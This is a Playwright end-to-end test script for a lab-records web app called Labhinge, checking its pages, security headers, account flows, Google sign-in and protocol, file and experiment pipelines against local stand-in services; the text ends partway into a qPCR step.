/**
 * Every pipeline, end to end, through the real interface.
 *
 *   npm run e2e:fakes &                 # stand-in model, email and Google
 *   NEXT_PUBLIC_APP_URL=http://127.0.0.1:3001 npm run build
 *   NEXT_PUBLIC_APP_URL=http://127.0.0.1:3001 LABHINGE_PILOT_MODE=1 \
 *   ANTHROPIC_API_KEY=sk-ant-fake ANTHROPIC_BASE_URL=http://127.0.0.1:4555 \
 *   RESEND_API_KEY=re_fake RESEND_BASE_URL=http://127.0.0.1:4556 \
 *   EMAIL_FROM="Labhinge <hello@labhinge.test>" LABHINGE_OWNER_EMAIL=owner@labhinge.test \
 *   GOOGLE_CLIENT_ID=fake GOOGLE_CLIENT_SECRET=fake GOOGLE_OAUTH_TOKEN_URL=http://127.0.0.1:4557/token \
 *   npx next start -p 3001 &
 *   npm run e2e
 *
 * CI runs exactly this (.github/workflows/labhinge.yml). NEXT_PUBLIC_APP_URL is
 * baked in at build time and must be the address the browser uses, or sign-in
 * redirects land on another host and lose their cookies.
 *
 * It signs up fresh labs each run, so it never touches existing data. Steps
 * fail softly: one broken pipeline is reported and the rest still run, so a
 * single run shows everything that is wrong. Any 5xx, page error or console
 * error during a step fails that step. Delete owner@labhinge.test between
 * runs against the same database, or the owner steps meet last run's account.
 */
import { createRequire } from 'node:module';
import { readFileSync } from 'node:fs';
import { chromium } from 'playwright';

const BASE = process.env.E2E_BASE_URL ?? 'http://127.0.0.1:3001';
const MODEL = process.env.E2E_FAKE_MODEL ?? 'http://127.0.0.1:4555';
const MAIL = process.env.E2E_FAKE_MAIL ?? 'http://127.0.0.1:4556';
const OWNER_EMAIL = process.env.E2E_OWNER_EMAIL ?? 'owner@labhinge.test';
const stamp = Date.now();
const results = [];
let current = '';
let stepErrors = [];

const browser = await chromium.launch(process.env.E2E_CHROMIUM ? { executablePath: process.env.E2E_CHROMIUM } : {});

// ── harness ───────────────────────────────────────────────────────────────

async function person(label) {
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, acceptDownloads: true });
  // Nothing outside the app is loaded, so a run means the same thing with or
  // without internet. An embedded Google Sheet is the app's job to show; what
  // Google's own page then does inside the frame is not this test's business.
  await context.route(/^https?:\/\/(?!127\.0\.0\.1|localhost)/, (route) => route.abort());
  const page = await context.newPage();
  page.on('pageerror', (e) => stepErrors.push(`[${label}] pageerror: ${e.message}`));
  page.on('console', (m) => {
    const text = m.text();
    // Only the app's own messages: an embedded third-party frame logs its own.
    const from = m.location()?.url ?? '';
    if (from && !from.startsWith(BASE)) return;
    // Prefetches abort when the driver navigates mid-flight: a race in the
    // driver, not the app. Real failures still show as 5xx or page errors.
    // A 404 the test asked for is asserted on its own, not as a console error.
    // ERR_TUNNEL_CONNECTION_FAILED: a sandbox without internet refusing an
    // outside resource (a Google logo), not the app failing.
    // ERR_INTERNET_DISCONNECTED: the step that turns the network off on purpose.
    if (m.type() === 'error' && !/Failed to fetch RSC payload|ERR_ABORTED|net::ERR_FAILED|ERR_TUNNEL_CONNECTION_FAILED|ERR_INTERNET_DISCONNECTED|status of 404/.test(text)) {
      stepErrors.push(`[${label}] console: ${text.slice(0, 300)}`);
    }
  });
  page.on('response', (r) => {
    if (r.status() >= 500) stepErrors.push(`[${label}] HTTP ${r.status()} ${r.request().method()} ${r.url()}`);
  });
  return { context, page, label };
}

async function step(name, fn) {
  current = name;
  stepErrors = [];
  const started = Date.now();
  try {
    await fn();
    if (stepErrors.length) throw new Error(stepErrors.join('\n      '));
    results.push({ name, ok: true, ms: Date.now() - started });
    console.log(`  ✓ ${name}`);
  } catch (error) {
    const message = (error?.message ?? String(error)).split('\n').slice(0, 8).join('\n      ');
    results.push({ name, ok: false, message });
    console.log(`  ✗ ${name}\n      ${message}`);
  }
}

function assert(condition, message) {
  if (!condition) throw new Error(message);
}

/** What a person can read. Not textContent: that includes Next's inline page data, which echoes the URL. */
async function bodyText(page) {
  return page.locator('body').innerText();
}

const NOT_FOUND = 'This page isn’t here';

/** Pages stream in after the browser's load event; wait for the real content, not the skeleton. */
async function settled(page) {
  await page.waitForFunction(() => !document.querySelector('[data-loading]'), null, { timeout: 15_000 }).catch(() => {});
}

/** Waits for visible text; hidden copies (closed menus, select options) do not count. */
async function expectText(page, text, timeout = 10_000) {
  await page.getByText(text, { exact: false }).and(page.locator(':visible')).first().waitFor({ timeout });
}

/**
 * Fetches from inside the page, so the browser's own cookies go with it. The
 * session cookie is Secure, which a Node-side client will not send over the
 * plain http the test server uses.
 */
async function browserFetch(page, path, init) {
  return page.evaluate(
    async ({ path, init }) => {
      const r = await fetch(path, init);
      const buf = new Uint8Array(await r.arrayBuffer());
      return { status: r.status, type: r.headers.get('content-type'), head: String.fromCharCode(...buf.slice(0, 16)), size: buf.length, disposition: r.headers.get('content-disposition') };
    },
    { path, init },
  );
}

async function fakeLog(base) {
  const r = await fetch(`${base}/__log`);
  return r.json();
}

async function clearFake(base) {
  await fetch(`${base}/__log`, { method: 'DELETE' });
}

async function lastEmailTo(to) {
  const log = await fakeLog(MAIL);
  return log.filter((e) => (e.body.to ?? []).includes(to)).at(-1)?.body ?? null;
}

async function waitForEmail(to, timeout = 10_000) {
  const end = Date.now() + timeout;
  while (Date.now() < end) {
    const email = await lastEmailTo(to);
    if (email) return email;
    await new Promise((r) => setTimeout(r, 250));
  }
  throw new Error(`no email reached ${to}`);
}

function linkIn(text, pathPart) {
  const match = (text ?? '').match(new RegExp(`https?://[^\\s)>"]*${pathPart}[^\\s)>"]*`));
  assert(match, `no ${pathPart} link in the email`);
  return match[0].replace(/^https?:\/\/[^/]+/, BASE);
}

async function signUp(page, { name, email, password = 'a-very-long-password', lab }) {
  await page.goto(`${BASE}/signup`);
  await page.fill('#name', name);
  await page.fill('#email', email);
  await page.fill('#password', password);
  if (lab !== undefined && (await page.locator('#workspaceName').count())) await page.fill('#workspaceName', lab);
  await page.check('#agreeTerms');
  await page.click('button[type=submit]:not([data-join-paste])');
}

async function logIn(page, email, password = 'a-very-long-password') {
  await page.goto(`${BASE}/login`);
  await page.fill('#email', email);
  await page.fill('#password', password);
  await page.click('button[type=submit]:not([data-join-paste])');
  await page.waitForURL(/\/(dashboard|start)/, { timeout: 20_000 });
}

const idFrom = (url) => url.match(/([0-9a-f-]{36})(?:[/?#]|$)/)?.[1];

// ── the people ────────────────────────────────────────────────────────────

const pi = await person('PI');
const student = await person('student');
const invitee = await person('invitee');
const outsider = await person('outsider');
const attacker = await person('attacker');

const piEmail = `pi-${stamp}@labhinge.test`;
const studentEmail = `student-${stamp}@labhinge.test`;
const inviteeEmail = `invitee-${stamp}@labhinge.test`;
const outsiderEmail = `outsider-${stamp}@labhinge.test`;
const ids = {};

console.log(`\nLabhinge pipelines against ${BASE}\n`);
const fakesUp = await fetch(`${MODEL}/__log`).then(() => true, () => false);
if (!fakesUp) console.log('  (fakes not running: AI and email steps will fail. Start node e2e/fakes.mjs)\n');

// ── 1. public pages ───────────────────────────────────────────────────────

console.log('Public pages');
for (const path of ['/', '/pricing', '/about', '/contact', '/privacy', '/terms', '/guide', '/changelog', '/developers', '/login', '/signup', '/forgot-password']) {
  await step(`${path} renders`, async () => {
    const r = await pi.page.goto(BASE + path);
    assert(r.status() === 200, `status ${r.status()}`);
    assert((await bodyText(pi.page)).includes('Labhinge'), 'brand name missing');
  });
}
await step('programs: the front page and a missing page answer in Markdown, the API in JSON, browsers in HTML', async () => {
  const ask = async (path, accept, method = 'GET') => {
    const r = await fetch(BASE + path, { method, headers: { accept } });
    return { status: r.status, type: r.headers.get('content-type') ?? '', vary: r.headers.get('vary') ?? '', cache: r.headers.get('cache-control') ?? '', body: await r.text() };
  };
  const browser = 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8';
  const md = await ask('/', 'text/markdown');
  assert(md.status === 200 && md.type.startsWith('text/markdown') && /accept/i.test(md.vary) && md.body.startsWith('# Labhinge'), JSON.stringify(md).slice(0, 300));
  const html = await ask('/', browser);
  // Next overwrites a page's Vary when it serves itself, so what keeps a cache from mixing the two up is no-store.
  assert(html.type.startsWith('text/html') && /no-store/.test(html.cache), `html front page: ${html.type}, ${html.cache}`);
  for (const path of ['/no-such-page', '/no/such/page']) {
    const missing = await ask(path, 'text/markdown');
    assert(missing.status === 404 && missing.type.startsWith('text/markdown') && missing.body.includes('/llms.txt'), `${path}: ${missing.status} ${missing.type}`);
    const page = await ask(path, browser);
    assert(page.status === 404 && page.type.startsWith('text/html'), `${path} in a browser: ${page.status} ${page.type}`);
  }
  for (const [path, method, status] of [['/api/no-such', 'GET', 404], ['/api/no-such', 'POST', 404], ['/api/export', 'GET', 401], ['/api/activity', 'GET', 401], ['/api/calendar/nope', 'GET', 404]]) {
    const r = await ask(path, '*/*', method);
    const body = JSON.parse(r.body);
    assert(r.status === status && body.error && body.code && body.hint, `${method} ${path}: ${r.status} ${r.body}`);
  }
  const wrong = await fetch(`${BASE}/api/export`, { method: 'DELETE' });
  assert(wrong.status === 405 && /GET/.test(wrong.headers.get('allow') ?? '') && (await wrong.json()).code === 'method_not_allowed', `wrong method: ${wrong.status}`);
  const options = await fetch(`${BASE}/api/chat`, { method: 'OPTIONS' });
  assert(options.status === 204 && options.headers.get('allow') === 'GET, POST, DELETE, HEAD, OPTIONS', `options: ${options.status} ${options.headers.get('allow')}`);
  // Every address llms.txt and the specification point at has to open.
  const links = [...(await ask('/llms.txt', '*/*')).body.matchAll(/\]\((https?:[^)]+)\)/g)].map((m) => new URL(m[1]).pathname);
  assert(links.length > 5, 'llms.txt has no links');
  for (const path of links) assert((await ask(path, browser)).status === 200, `llms.txt links to ${path}, which does not open`);
  const spec = JSON.parse((await ask('/openapi.json', 'application/json')).body);
  assert(spec.openapi.startsWith('3.') && Object.keys(spec.paths).length > 5, 'no specification');
  for (const [path, item] of Object.entries(spec.paths)) {
    const r = await ask(path.replace(/\{\w+\}/g, '00000000-0000-4000-8000-000000000000'), '*/*');
    assert(item.get.responses[r.status], `${path} answered ${r.status}, which the specification does not list`);
  }
});
await step('sign-up links the Terms and Privacy, and they say what the code does', async () => {
  await pi.page.goto(`${BASE}/signup`);
  for (const href of ['/terms', '/privacy']) {
    assert(await pi.page.locator(`a[href="${href}"]`).count(), `sign-up has no link to ${href}`);
  }
  await pi.page.goto(`${BASE}/terms`);
  const terms = await bodyText(pi.page);
  assert(terms.includes('renews automatically') && terms.includes('HIPAA'), 'terms miss renewal or regulated data');
  // Nothing named on this server, so the page must say so rather than invent one.
  assert(terms.includes('No contact address has been set up'), 'terms invented a contact');
  await pi.page.goto(`${BASE}/privacy`);
  const privacy = await bodyText(pi.page);
  assert(privacy.includes('Anthropic') && privacy.includes('PDF'), 'privacy does not say what the AI is sent');
  assert(!/never sent/i.test(privacy), 'privacy still promises files are never sent');
});
await step('tab icon is served and robots.txt keeps crawlers out of lab records', async () => {
  const html = await fetch(BASE + '/').then((r) => r.text());
  const icon = html.match(/<link rel="icon" href="([^"]+)"/)?.[1];
  assert(icon, 'no icon link on the home page');
  const r = await fetch(BASE + icon);
  assert(r.status === 200 && r.headers.get('content-type') === 'image/svg+xml', `icon ${r.status}`);
  const robots = await fetch(BASE + '/robots.txt').then((x) => x.text());
  assert(/Disallow: \/\n/.test(robots) && robots.includes('Allow: /pricing'), robots);
});
await step('the unused image optimizer is switched off (open Next 14 advisories)', async () => {
  const r = await fetch(`${BASE}/_next/image?url=%2Fguide%2Fcompare.jpg&w=64&q=75`);
  assert(r.status === 404, `optimizer answered ${r.status}`);
});
await step('security headers: no framing by other sites, no referrer leaks, no sniffing', async () => {
  for (const path of ['/', '/login', '/dashboard', '/api/version']) {
    const r = await fetch(BASE + path, { redirect: 'manual' });
    const h = Object.fromEntries(r.headers);
    assert(h['x-frame-options'] === 'SAMEORIGIN', `${path}: x-frame-options ${h['x-frame-options']}`);
    assert(/frame-ancestors 'self'/.test(h['content-security-policy'] ?? ''), `${path}: no frame-ancestors`);
    assert(h['x-content-type-options'] === 'nosniff', `${path}: no nosniff`);
    assert(h['referrer-policy'] === 'strict-origin-when-cross-origin', `${path}: referrer-policy ${h['referrer-policy']}`);
    assert(!h['x-powered-by'], `${path}: still says x-powered-by`);
  }
});
await step('signed-out visitor is sent to log in', async () => {
  await pi.page.goto(`${BASE}/dashboard`);
  assert(pi.page.url().includes('/login'), `ended at ${pi.page.url()}`);
});
await step('unknown address shows a 404 page, not a crash', async () => {
  const r = await pi.page.goto(`${BASE}/no-such-page-${stamp}`);
  assert(r.status() === 404, `status ${r.status()}`);
});

// ── 2. sign up, log in, reset password ─────────────────────────────────────

console.log('\nAccounts');
await step('sign-up refuses a short password', async () => {
  await signUp(pi.page, { name: 'Dr Pat Investigator', email: piEmail, password: 'short', lab: 'Pipeline Lab' });
  // minLength stops the browser submitting; the page must not move on.
  await pi.page.waitForTimeout(500);
  assert(pi.page.url().includes('/signup'), 'short password was accepted');
});
await step('sign-up refuses an account that did not agree to the Terms, even past the browser', async () => {
  await pi.page.goto(`${BASE}/signup`);
  await pi.page.fill('#name', 'Dr Pat Investigator');
  await pi.page.fill('#email', `noagree-${stamp}@labhinge.test`);
  await pi.page.fill('#password', 'a-very-long-password');
  await pi.page.fill('#workspaceName', 'No Agreement Lab');
  // Strip the browser's own check, as a script would, to reach the server.
  await pi.page.evaluate(() => document.getElementById('agreeTerms')?.removeAttribute('required'));
  await pi.page.click('button[type=submit]:not([data-join-paste])');
  await expectText(pi.page, 'Tick the box to agree');
  assert(pi.page.url().includes('/signup'), 'an account was made without agreement');
});
await step('sign-up refuses a disposable address', async () => {
  await signUp(pi.page, { name: 'Dr Pat Investigator', email: `x${stamp}@mailinator.com`, lab: 'Pipeline Lab' });
  await expectText(pi.page, 'permanent address');
});
await step('sign-up refuses an address that cannot exist', async () => {
  await signUp(pi.page, { name: 'Dr Pat Investigator', email: 'f@gmail.com', lab: 'Pipeline Lab' });
  await expectText(pi.page, 'not a real Gmail address');
});
await step('sign-up creates the lab and lands on the dashboard', async () => {
  await clearFake(MAIL);
  await signUp(pi.page, { name: 'Dr Pat Investigator', email: piEmail, lab: 'Pipeline Lab' });
  await pi.page.waitForURL('**/dashboard', { timeout: 20_000 });
  const text = await bodyText(pi.page);
  assert(text.includes('Pipeline Lab'), 'lab name not shown');
  // New labs get an example project; the demo lab's own records must not show.
  assert(!text.includes('Demo Environmental') && !text.includes('Baseline GAC column'), 'LEAK: another lab’s records are visible');
});
await step('welcome email is sent on sign-up', async () => {
  const email = await waitForEmail(piEmail);
  assert(/welcome|labhinge/i.test(email.subject), `subject: ${email.subject}`);
});
await step('the same address cannot sign up twice', async () => {
  await outsider.page.goto(BASE);
  await signUp(outsider.page, { name: 'Copy', email: piEmail, lab: 'Copy Lab' });
  await expectText(outsider.page, 'already exists');
});
await step('log out, wrong password refused, right password accepted', async () => {
  await pi.page.goto(`${BASE}/settings`);
  await pi.page.getByRole('button', { name: /^(Log out|Sign out)$/ }).first().click();
  await pi.page.waitForURL(/\/(login|$)/, { timeout: 10_000 });
  await pi.page.goto(`${BASE}/dashboard`);
  assert(pi.page.url().includes('/login'), 'still signed in after logging out');
  await pi.page.fill('#email', piEmail);
  await pi.page.fill('#password', 'not-the-password-at-all');
  await pi.page.click('button[type=submit]:not([data-join-paste])');
  await expectText(pi.page, 'ncorrect');
  await logIn(pi.page, piEmail);
});
await step('forgot password emails a working reset link', async () => {
  await clearFake(MAIL);
  await outsider.page.goto(`${BASE}/forgot-password`);
  await outsider.page.fill('#email', piEmail);
  await outsider.page.click('button[type=submit]:not([data-join-paste])');
  await expectText(outsider.page, 'email');
  const email = await waitForEmail(piEmail);
  const link = linkIn(email.text, '/reset-password');
  await outsider.page.goto(link);
  await outsider.page.fill('#password', 'a-brand-new-password');
  await outsider.page.click('button[type=submit]:not([data-join-paste])');
  await expectText(outsider.page, 'Password updated');
  // The old password must stop working and the new one must work.
  const check = await person('reset-check');
  await check.page.goto(`${BASE}/login`);
  await check.page.fill('#email', piEmail);
  await check.page.fill('#password', 'a-very-long-password');
  await check.page.click('button[type=submit]:not([data-join-paste])');
  await expectText(check.page, 'ncorrect');
  await logIn(check.page, piEmail, 'a-brand-new-password');
  await check.context.close();
  // The link is single use.
  await outsider.page.context().clearCookies();
  await outsider.page.goto(link);
  await outsider.page.fill('#password', 'yet-another-password-1');
  await outsider.page.click('button[type=submit]:not([data-join-paste])');
  await expectText(outsider.page, /expired|invalid|used|no longer/i);
});
await step('the PI is still signed in after resetting from another browser, or is sent to log in', async () => {
  await pi.page.goto(`${BASE}/dashboard`);
  if (pi.page.url().includes('/login')) await logIn(pi.page, piEmail, 'a-brand-new-password');
});
await step('forgot password says the same thing for unknown and known addresses (no account probing)', async () => {
  const said = [];
  for (const address of [`nobody-${stamp}@labhinge.test`, piEmail]) {
    await outsider.page.goto(`${BASE}/forgot-password`);
    await outsider.page.fill('#email', address);
    await outsider.page.click('button[type=submit]:not([data-join-paste])');
    await expectText(outsider.page, 'If an account exists');
    said.push((await outsider.page.locator('[role=status], form p').allTextContents()).join(' '));
  }
  assert(said[0] === said[1], `different replies:\n${said.join('\n')}`);
});

// ── 2b. Google sign-in ─────────────────────────────────────────────────────

/**
 * Runs Google sign-in against the stand-in: the redirect to Google is caught,
 * and the callback is called with a code the fake turns into that address.
 */
async function googleSignIn(page, email, { forgeState = false } = {}) {
  await page.route('https://accounts.google.com/**', (r) => r.fulfill({ status: 200, body: 'google' }));
  const toGoogle = page.waitForRequest(/accounts\.google\.com/);
  await page.goto(`${BASE}/api/auth/google`);
  const state = forgeState ? 'forged-state' : new URL((await toGoogle).url()).searchParams.get('state');
  await page.goto(`${BASE}/api/auth/google/callback?code=${encodeURIComponent(email)}&state=${state}`);
}

console.log('\nGoogle sign-in');
const probe = await person('probe');
const googleUp = await probe.page.goto(`${BASE}/login`).then(() => probe.page.getByText('Continue with Google').count());
await probe.context.close();
if (!googleUp) console.log('  (Google sign-in not configured on the server: skipped)');
else {
  const victimEmail = `victim-${stamp}@labhinge.test`;
  await step('a new person signs in with Google and gets a lab of their own', async () => {
    const g = await person('google');
    await googleSignIn(g.page, `newgoogle-${stamp}@labhinge.test`);
    await g.page.waitForURL('**/dashboard', { timeout: 20_000 });
    await expectText(g.page, `newgoogle-${stamp}`);
    await g.context.close();
  });
  await step('a forged sign-in state is refused', async () => {
    const g = await person('forged');
    await googleSignIn(g.page, `newgoogle-${stamp}@labhinge.test`, { forgeState: true });
    assert(g.page.url().includes('/login?error=google_state'), `ended at ${g.page.url()}`);
    await g.context.close();
  });
  await step('someone who registered another person’s address loses access when the real owner signs in with Google', async () => {
    const squatter = await person('squatter');
    await signUp(squatter.page, { name: 'Squatter', email: victimEmail, password: 'squatter-password-1', lab: 'Squatter Lab' });
    await squatter.page.waitForURL('**/dashboard', { timeout: 20_000 });
    const victim = await person('victim');
    await googleSignIn(victim.page, victimEmail);
    await victim.page.waitForURL('**/dashboard', { timeout: 20_000 });
    // The squatter's session ended and their password no longer works.
    await squatter.page.goto(`${BASE}/dashboard`);
    assert(squatter.page.url().includes('/login'), 'SECURITY: the squatter is still signed in');
    await squatter.page.fill('#email', victimEmail);
    await squatter.page.fill('#password', 'squatter-password-1');
    await squatter.page.click('button[type=submit]:not([data-join-paste])');
    await expectText(squatter.page, 'ncorrect');
    await squatter.context.close();
    await victim.context.close();
  });
}

// ── 3. lab records: projects, protocols, experiments ──────────────────────

const csv = Buffer.from('time_min,absorbance\n0,0.01\n5,0.12\n10,0.25\n15,0.31\n20,0.44\n');
const pdf = Buffer.from('%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj 2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj 3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 200]>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF\n');
const png = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==', 'base64');
const file = (name, mimeType, buffer) => ({ name, mimeType, buffer });

console.log('\nProjects, protocols, experiments');
const P = pi.page;
await step('create a project', async () => {
  await P.goto(`${BASE}/projects/new`);
  await P.fill('#name', 'Tensiometer Surface Study');
  await P.fill('#researchQuestion', 'Does the soil extract lower surface tension?');
  await P.fill('#tags', 'surface tension, soil');
  await P.getByRole('button', { name: 'Create project' }).click();
  await P.waitForURL(/\/projects\/[0-9a-f-]{36}$/, { timeout: 20_000 });
  ids.project = idFrom(P.url());
  await expectText(P, 'Tensiometer Surface Study');
});
await step('edit the project', async () => {
  await P.goto(`${BASE}/projects/${ids.project}/edit`);
  await P.fill('#description', 'Field samples from three sites.');
  await P.getByRole('button', { name: 'Save changes' }).click();
  await P.waitForURL(new RegExp(`/projects/${ids.project}$`), { timeout: 20_000 });
  await expectText(P, 'Field samples from three sites.');
});
await step('upload into a project folder', async () => {
  await P.goto(`${BASE}/projects/${ids.project}`);
  await P.fill('#project-folder', 'Raw data');
  await P.locator('input[aria-label="Choose files to upload"]').setInputFiles(file('site-a.csv', 'text/csv', csv));
  await expectText(P, 'Added to');
  await P.reload();
  await expectText(P, 'site-a.csv');
  await expectText(P, 'Raw data');
});
await step('create a protocol with its Word/PDF file', async () => {
  await P.goto(`${BASE}/protocols/new`);
  await P.fill('#name', 'Du Noüy Ring Tensiometry');
  await P.fill('#description', 'Ring method for surface tension');
  await P.selectOption('#projectId', ids.project);
  await P.setInputFiles('#protocolFile', file('ring-method.pdf', 'application/pdf', pdf));
  await P.fill('#body', '1. Flame the ring.\n2. Zero the balance.\n3. Read three times.');
  await P.getByRole('button', { name: 'Create protocol' }).click();
  await P.waitForURL(/\/protocols\/[0-9a-f-]{36}$/, { timeout: 20_000 });
  ids.protocol = idFrom(P.url());
  await expectText(P, 'Open ring-method.pdf');
});
await step('the protocol file downloads', async () => {
  const href = await P.getByRole('link', { name: 'Open ring-method.pdf' }).getAttribute('href');
  assert(/^\/files\/[0-9a-f-]{36}$/.test(href), `opens ${href}, not the file page`);
  assert((await P.getByRole('link', { name: 'Open ring-method.pdf' }).getAttribute('target')) === '_blank', 'does not open in a new tab');
  const r = await browserFetch(P, href.replace('/files/', '/api/files/'));
  assert(r.status === 200, `status ${r.status}`);
  assert(r.head.startsWith('%PDF'), 'not the uploaded PDF');
});
await step('add a photo to the protocol folder', async () => {
  await P.locator('input[aria-label="Choose files to upload"]').setInputFiles(file('ring-setup.png', 'image/png', png));
  await expectText(P, 'Added to');
  await P.reload();
  await expectText(P, 'ring-setup.png');
});
await step('save a new protocol version', async () => {
  await P.locator('[data-update-protocol] summary').click();
  await P.fill('#changeNote', 'Read five times, not three');
  await P.fill('#body', '1. Flame the ring.\n2. Zero the balance.\n3. Read five times.');
  await P.getByRole('button', { name: 'Save new version' }).click();
  await expectText(P, 'Saved as v2');
  await expectText(P, 'Read five times, not three');
  // The next version starts from this one, not from an empty box.
  assert((await P.inputValue('#body')).includes('Read five times'), 'the method box did not start from the current version');
  // The protocol's Word/PDF carries over unless a new one is chosen.
  assert((await P.getByRole('link', { name: 'Open ring-method.pdf' }).count()) >= 1, 'the protocol file was dropped from the new version');
});
await step('upload a revised protocol file straight into a new version', async () => {
  await P.fill('#changeNote', 'Revised SOP from the department');
  await P.setInputFiles('#protocolFile', file('ring-method-rev2.pdf', 'application/pdf', pdf));
  await P.getByRole('button', { name: 'Save new version' }).click();
  await expectText(P, 'Saved as v3');
  await expectText(P, 'Open ring-method-rev2.pdf');
  // The dropdown now offers the new file as the current one.
  const chosen = await P.locator('#fileId option:checked').textContent();
  assert(chosen.includes('ring-method-rev2.pdf'), `current file shown as ${chosen}`);
});
await step('a revised text file becomes the method, and the change is shown', async () => {
  await P.fill('#changeNote', 'Department SOP, typed up');
  const sop = '1. Flame the ring.\n2. Zero the balance.\n3. Read five times.\n4. Rinse with 10 mL ethanol.\n' +
    Array.from({ length: 400 }, (_, i) => `${i + 5}. Wash the coverslip in buffer.`).join('\n');
  await P.setInputFiles('#protocolFile', file('ring-method-rev4.txt', 'text/plain', Buffer.from(sop)));
  await P.getByRole('button', { name: 'Save new version' }).click();
  await expectText(P, 'The method now reads from the file');
  const diff = P.locator('[data-version-diff]').first();
  await diff.locator('summary').click();
  await expectText(diff, 'Rinse with 10 mL ethanol');
  assert((await diff.locator('.text-ok').count()) >= 1, 'the added line is not marked');
  assert((await P.inputValue('#body')).includes('404. Wash'), 'a long method lost its last steps');
});
await step('a refused save and a dropped connection both keep what was typed', async () => {
  await P.goto(`${BASE}/protocols/new`);
  await P.fill('#name', 'Kept');
  await P.fill('#body', 'Step 1. Flame the ring.');
  await P.setInputFiles('#protocolFile', file('bad.pdf', 'application/pdf', Buffer.from('not a pdf')));
  await P.getByRole('button', { name: 'Create protocol' }).click();
  await expectText(P, 'is not really a .pdf file');
  await P.waitForTimeout(300);
  assert((await P.inputValue('#body')) === 'Step 1. Flame the ring.', 'the refused form was emptied');
  await P.setInputFiles('#protocolFile', []);
  await P.context().setOffline(true);
  await P.getByRole('button', { name: 'Create protocol' }).click();
  await expectText(P, 'What you typed is still here');
  await P.context().setOffline(false);
  await P.waitForTimeout(300);
  assert((await P.inputValue('#body')) === 'Step 1. Flame the ring.', 'the text went with the connection');
});
await step('a protocol version’s file cannot be deleted out from under it', async () => {
  await P.goto(`${BASE}/files`);
  const row = P.locator('li', { has: P.locator('a[data-file-link]', { hasText: 'ring-method-rev4.txt' }) });
  P.once('dialog', (d) => d.accept());
  await row.locator('[data-file-options] > summary').click();
  await row.getByRole('button', { name: 'Delete' }).click();
  await expectText(P, 'That file was kept, not deleted');
  await expectText(P, 'ring-method-rev4.txt');
});
await step('every file previews on hover and opens in its own tab', async () => {
  await P.goto(`${BASE}/files`);
  const link = P.locator('a[data-file-link]', { hasText: 'ring-setup.png' }).first();
  await link.hover();
  await P.locator('[data-file-preview] img').waitFor({ timeout: 5000 });
  const text = P.locator('a[data-file-link]', { hasText: 'ring-method-rev4.txt' }).first();
  await text.hover();
  await expectText(P.locator('[data-file-preview]'), 'Rinse with 10 mL ethanol');
  const [tab] = await Promise.all([P.context().waitForEvent('page'), link.click()]);
  await tab.waitForLoadState();
  assert(/\/files\/[0-9a-f-]{36}$/.test(tab.url()), `opened ${tab.url()}`);
  await tab.locator('#main img[alt="ring-setup.png"]').waitFor({ timeout: 10_000 });
  await tab.close();
});
await step('record an experiment with conditions and a protocol', async () => {
  await P.goto(`${BASE}/projects/${ids.project}/experiments/new`);
  await P.fill('#title', 'Extract batch 1 at 25 C');
  await P.fill('#performedOn', '2026-10-20');
  await P.selectOption('#status', 'completed');
  await P.fill('#objective', 'Baseline surface tension of batch 1.');
  await P.selectOption('#protocolVersionId', { index: 1 });
  await P.locator('input[name=conditionName]').nth(0).fill('Temperature');
  await P.locator('input[name=conditionValue]').nth(0).fill('25');
  await P.locator('input[name=conditionUnit]').nth(0).fill('°C');
  await P.fill('#dataLocation', 'Lab PC D:\\Tensiometer\\2026-10-20');
  await P.fill('#notes', 'Ring flamed between readings.');
  await P.getByRole('button', { name: 'Save experiment' }).click();
  await P.waitForURL(/\/experiments\/[0-9a-f-]{36}$/, { timeout: 20_000 });
  ids.experiment = idFrom(P.url());
  // The URL changes before the record has streamed in; wait for it.
  for (const want of ['Extract batch 1 at 25 C', 'Temperature', 'Du Noüy Ring Tensiometry', 'D:\\Tensiometer']) {
    await expectText(P, want);
  }
});
await step('conditions pasted from a spreadsheet fill one row each, and Enter moves down', async () => {
  await P.goto(`${BASE}/projects/${ids.project}/experiments/new`);
  try {
  const first = P.locator('input[name=conditionName]').first();
  await first.waitFor();
  await first.evaluate((el, text) => {
    const data = new DataTransfer();
    data.setData('text/plain', text);
    el.dispatchEvent(new ClipboardEvent('paste', { clipboardData: data, bubbles: true, cancelable: true }));
  }, 'Condition\tValue\tUnit\nTemperature\t30\t°C\npH\t7.4\t\nStir speed 300 rpm');
  const names = P.locator('input[name=conditionName]');
  await P.waitForFunction(() => document.querySelectorAll('input[name=conditionName]')[2]?.value === 'Stir speed');
  const rows = await names.evaluateAll((els) => els.map((el) => el.value));
  assert(rows[0] === 'Temperature' && rows[1] === 'pH', `rows after paste: ${rows.join(' | ')}`);
  assert((await P.locator('input[name=conditionValue]').nth(1).inputValue()) === '7.4', 'pH value not split out');
  assert((await P.locator('input[name=conditionUnit]').nth(2).inputValue()) === 'rpm', 'unit not split out');
  // Enter in the last row adds a row and moves there, instead of submitting.
  const count = await names.count();
  await P.locator('input[name=conditionUnit]').nth(count - 1).press('Enter');
  await P.waitForFunction((n) => document.querySelectorAll('input[name=conditionName]').length === n + 1, count);
  const focused = await P.waitForFunction((want) => document.activeElement?.getAttribute('data-condition') === want, `${count}-unit`, { timeout: 5_000 })
    .then(() => `${count}-unit`, async () => P.evaluate(() => document.activeElement?.getAttribute('data-condition')));
  assert(focused === `${count}-unit`, `focus after Enter: ${focused}`);
  assert(P.url().endsWith('/experiments/new'), 'Enter submitted the form');
  } finally {
    // The next steps carry on from the saved experiment, pass or fail.
    await P.goto(`${BASE}/experiments/${ids.experiment}`);
  }
});
await step('upload a CSV to the experiment and get a dataset', async () => {
  await P.setInputFiles(`#upload-${ids.experiment}`, file('run1.csv', 'text/csv', csv));
  const link = P.locator('a[href^="/datasets/"]').first();
  for (let i = 0; i < 10 && !(await link.count()); i++) {
    await P.waitForTimeout(1000);
    await P.reload();
  }
  ids.dataset = idFrom(await link.getAttribute('href'));
  await P.goto(`${BASE}/datasets/${ids.dataset}`);
  await expectText(P, 'absorbance');
});
await step('paste qPCR results into an experiment: knockdown called, the bar is adjustable, Start here shows it', async () => {
  await P.goto(`${BASE}/experiments/${ids.experiment}`);
